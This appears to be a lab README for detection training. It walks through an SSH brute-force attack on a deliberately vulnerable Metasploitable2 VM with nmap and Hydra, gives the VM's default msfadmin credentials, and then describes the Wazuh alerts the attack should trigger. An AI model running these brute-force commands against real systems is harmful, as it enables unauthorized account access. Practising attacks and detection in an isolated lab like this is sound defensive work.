# Scenario 01: SSH Brute-Force

**MITRE ATT&CK technique:** T1110 — Brute Force (Credential Access)
**Target:** Metasploitable2 (intentionally weak SSH creds)
**Difficulty:** beginner

This is the best first scenario: fast to set up, easy to understand, and a
perfect introduction to how Wazuh's `authentication_failures` rule group
works.

## Setup

```bash
cd scenarios/01-ssh-bruteforce
vagrant up
ansible-playbook -i inventory.ini ../../ansible/wazuh-agent.yml \
  -e wazuh_manager_ip=192.168.56.5
```

Confirm from the target:
```bash
vagrant ssh metasploitable2 -c "sudo systemctl status wazuh-agent"
```

## Attack walkthrough (from Kali)

1. **Recon** — confirm SSH is open:
   ```bash
   nmap -p22 -sV 192.168.56.20
   ```

2. **Brute force with Hydra**, using a small wordlist (rockyou.txt subset
   is fine, or build a tiny custom list for speed):
   ```bash
   hydra -l msfadmin -P /usr/share/wordlists/rockyou.txt \
     ssh://192.168.56.20 -t 4
   ```
   Metasploitable2's real credentials are `msfadmin:msfadmin` by design —
   Hydra will find it, simulating a successful brute-force compromise.

3. **Confirm access**:
   ```bash
   ssh msfadmin@192.168.56.20
   ```

## What Wazuh should show

- Wazuh's built-in `sshd` decoder parses `/var/log/auth.log` on the
  target and classifies repeated failed logins under rule group
  `authentication_failures`.
- Default rule **5712** ("sshd: Multiple authentication failures") fires
  after several failed attempts within a short window — this is the core
  brute-force detection, no custom rule needed for the basic case.
- A **successful** login immediately after many failures is the real
  signal of compromise — this is where a custom correlation rule adds
  value. See `wazuh-rules/ssh-bruteforce-success.xml` in the repo root
  for a starter rule that raises severity specifically for that pattern.
- Check the alert in the dashboard: Security Events → filter
  `rule.groups: authentication_failed`.

## Cleanup

```bash
vagrant destroy -f
```
